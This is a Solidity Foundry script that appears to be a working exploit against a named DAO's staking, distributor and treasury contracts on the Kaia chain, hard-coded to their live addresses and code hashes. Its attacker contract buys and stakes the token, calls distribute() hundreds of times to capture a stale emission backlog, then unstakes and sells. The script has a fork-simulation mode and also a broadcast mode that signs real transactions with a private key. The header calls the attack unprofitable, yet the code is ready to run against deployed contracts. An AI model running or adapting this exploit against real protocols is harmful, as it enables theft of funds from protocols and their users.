// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

// EX-424 Kronos DAO (Kaia chain id 8217) permissionless stale-emission backlog capture.
// DEFAULT IS DRY-RUN / FORK SIMULATION. Broadcast requires run.sh --broadcast,
// CONFIRM_BROADCAST=YES and PRIVATE_KEY from env only. Keys never stored/printed.
// NO-GO ECONOMICALLY: hard-capped by 33.155 KLAY exit pool (~$0.81) < $5.

interface Vm {
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function deal(address who, uint256 newBalance) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
}

interface IERC20X {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IStakingX {
    function stake(uint256 _amount, address _recipient) external returns (bool);
    function claim(address _recipient) external;
    function unstake(uint256 _amount, bool _trigger) external;
    function rebase() external;
    function warmupPeriod() external view returns (uint256);
}
interface IDistributorX {
    function distribute() external returns (bool);
    function nextRewardAt(uint256 rate) external view returns (uint256);
    function info(uint256 i) external view returns (uint256 rate, address recipient);
}
interface ITreasuryX {
    function excessReserves() external view returns (uint256);
    function totalReserves() external view returns (uint256);
}
interface IRouterX {
    struct SwapParams {
        address to;
        address[] path;
        address[] pool;
        uint256 deadline;
    }
    function swapExactETHForTokens(uint256 amountOutMin, SwapParams calldata p) external payable returns (uint256[] memory);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, SwapParams calldata p) external returns (uint256[] memory);
}

contract KronosAttacker {
    address constant STAKING = 0x39281362641Da798De3801B23BFBA19155B57f13;
    address constant SKRONOS = 0x6555F93f608980526B5cA79b3bE2d4EdadB5C562;
    address constant KRNO = 0xD676e57Ca65b827fEb112AD81Ff738E7B6c1048d;
    address constant DISTRIBUTOR = 0x9DeA4aCBD3DAa3807BfAF27d75E1D91f0CABad70;
    address constant ROUTER = 0xe0fbB27D0E7F3a397A67a9d4864D4f4DD7cF8cB9;
    address constant WKLAY = 0x19Aac5f612f524B754CA7e7c41cbFa2E981A4432;

    receive() external payable {}

    function attack(uint256 nDistribute, address payable beneficiary)
        external payable
        returns (uint256 spent, uint256 krnoBought, uint256 krnoAfterUnstake, uint256 klayReceived)
    {
        spent = msg.value;
        IRouterX r = IRouterX(ROUTER);
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WKLAY; pathBuy[1] = KRNO;
        address[] memory pool = new address[](1);
        pool[0] = address(0);
        uint256[] memory out = r.swapExactETHForTokens{value: msg.value}(
            0, IRouterX.SwapParams({to: address(this), path: pathBuy, pool: pool, deadline: block.timestamp})
        );
        krnoBought = out[1];
        IERC20X(KRNO).approve(STAKING, type(uint256).max);
        IStakingX(STAKING).stake(krnoBought, address(this));
        for (uint256 i = 0; i < nDistribute; i++) {
            IDistributorX(DISTRIBUTOR).distribute();
        }
        IStakingX(STAKING).rebase();
        IStakingX(STAKING).rebase();
        IStakingX(STAKING).claim(address(this));
        uint256 sK = IERC20X(SKRONOS).balanceOf(address(this));
        IERC20X(SKRONOS).approve(STAKING, type(uint256).max);
        IStakingX(STAKING).unstake(sK, false);
        krnoAfterUnstake = IERC20X(KRNO).balanceOf(address(this));
        IERC20X(KRNO).approve(ROUTER, type(uint256).max);
        address[] memory pathSell = new address[](2);
        pathSell[0] = KRNO; pathSell[1] = WKLAY;
        uint256[] memory sellOut = r.swapExactTokensForETH(
            krnoAfterUnstake, 0,
            IRouterX.SwapParams({to: beneficiary, path: pathSell, pool: pool, deadline: block.timestamp})
        );
        klayReceived = sellOut[sellOut.length - 1];
    }
}

contract KronosExploit {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant KRNO = 0xD676e57Ca65b827fEb112AD81Ff738E7B6c1048d;
    address constant SKRNO = 0x6555F93f608980526B5cA79b3bE2d4EdadB5C562;
    address constant STAKING = 0x39281362641Da798De3801B23BFBA19155B57f13;
    address constant DISTRIBUTOR = 0x9DeA4aCBD3DAa3807BfAF27d75E1D91f0CABad70;
    address constant TREASURY = 0x03c812eE50e244909efE72e8c729976ACc5C16bb;
    address constant PAIR = 0x193CE4066AEBe1911FEb03425d4312A7B6514081;

    bytes32 constant H_KRNO   = 0xa8f05cb56c4bf084701e1f54fd6df2716e5d49c618dcde8c6cbe6c033eb781de;
    bytes32 constant H_SKRNO  = 0xc224dc3bf2e902c8f06f8d261510e3b8d217d7d77dab16ec0b5fb13cd25273e1;
    bytes32 constant H_STAKING= 0x68cd0de1b145f213dc96b373960ec28e3dd9ed4eaf4b8a87fa40e64b5489b268;
    bytes32 constant H_DIST   = 0xdd2215bf4a758a12af0103fef9724ddcd336ceb00cc1b9bedb6a912efc101d89;
    bytes32 constant H_TREAS  = 0x986e46d336434fd9fab7d90284d65f6e0c0533239c94e735501002fb92e76ded;

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function _codeHash(address a) internal view returns (bytes32 h) {
        assembly { h := extcodehash(a) }
    }

    function _preflightLive() internal view {
        require(block.chainid == 8217, "wrong chain: expected Kaia 8217");
        require(_codeHash(KRNO) == H_KRNO, "KRNO code changed");
        require(_codeHash(SKRNO) == H_SKRNO, "sKRNO code changed");
        require(_codeHash(STAKING) == H_STAKING, "Staking code changed");
        require(_codeHash(DISTRIBUTOR) == H_DIST, "Distributor code changed");
        require(_codeHash(TREASURY) == H_TREAS, "Treasury code changed");
        require(IStakingX(STAKING).warmupPeriod() == 0, "warmupPeriod changed");
        (uint256 rate, address recipient) = IDistributorX(DISTRIBUTOR).info(0);
        require(rate == 2430 && recipient == STAKING, "distributor info changed");
        require(IERC20X(KRNO).totalSupply() == 5995190403436826, "KRNO totalSupply changed");
        require(IERC20X(KRNO).balanceOf(STAKING) == 5487951328945135, "Staking KRNO balance changed");
        require(ITreasuryX(TREASURY).excessReserves() == 6732215881159710, "Treasury backlog changed");
        require(PAIR.balance == 33155148785507234814, "KLAY pool balance changed");
        require(IERC20X(KRNO).balanceOf(PAIR) == 4787465933444, "KRNO pool balance changed");
    }

    function _execute(uint256 spend, address actor) internal {
        uint256 beforeBal = actor.balance;
        uint256 g0 = gasleft();
        KronosAttacker a = new KronosAttacker();
        (uint256 spent, uint256 bought, uint256 afterUnstake, uint256 sold) =
            a.attack{value: spend}(307, payable(actor));
        uint256 gasUsed = g0 - gasleft();
        emit log_named_uint("spend_wei", spent);
        emit log_named_uint("KRNO_bought_raw", bought);
        emit log_named_uint("KRNO_after_unstake_raw", afterUnstake);
        emit log_named_uint("KLAY_sold_wei", sold);
        emit log_named_uint("net_before_gas_wei", sold > spent ? sold - spent : 0);
        emit log_named_uint("gas_used_estimate", gasUsed);
        emit log_named_uint("actor_klay_delta_wei", actor.balance >= beforeBal ? actor.balance - beforeBal : 0);
        emit log_named_uint("KRNO_totalSupply_post", IERC20X(KRNO).totalSupply());
        emit log_named_uint("Treasury_excessReserves_post", ITreasuryX(TREASURY).excessReserves());
    }

    function run() external {
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL env required");
        uint256 spend = vm.envOr("SPEND_WEI", uint256(400 ether));
        bool dryRun = vm.envOr("DRY_RUN", true);
        if (dryRun) {
            vm.createSelectFork(rpc);
            _preflightLive();
            address attacker = address(0xA11CE);
            vm.deal(attacker, spend + 1 ether);
            vm.startPrank(attacker, attacker);
            emit log_named_string("mode", "DRY_RUN_FORK_SIMULATION_ONLY_NO_BROADCAST");
            emit log_named_uint("chain_id", block.chainid);
            emit log_named_uint("fork_block", block.number);
            _execute(spend, attacker);
            vm.stopPrank();
            return;
        }
        _preflightLive();
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(sender != address(0), "bad PRIVATE_KEY");
        require(sender.balance >= spend + 0.2 ether, "insufficient KLAY for spend + gas");
        emit log_named_string("mode", "BROADCAST");
        emit log_named_uint("chain_id", block.chainid);
        emit log_named_uint("signer_balance_wei", sender.balance);
        vm.startBroadcast(pk);
        _execute(spend, sender);
        vm.stopBroadcast();
    }
}
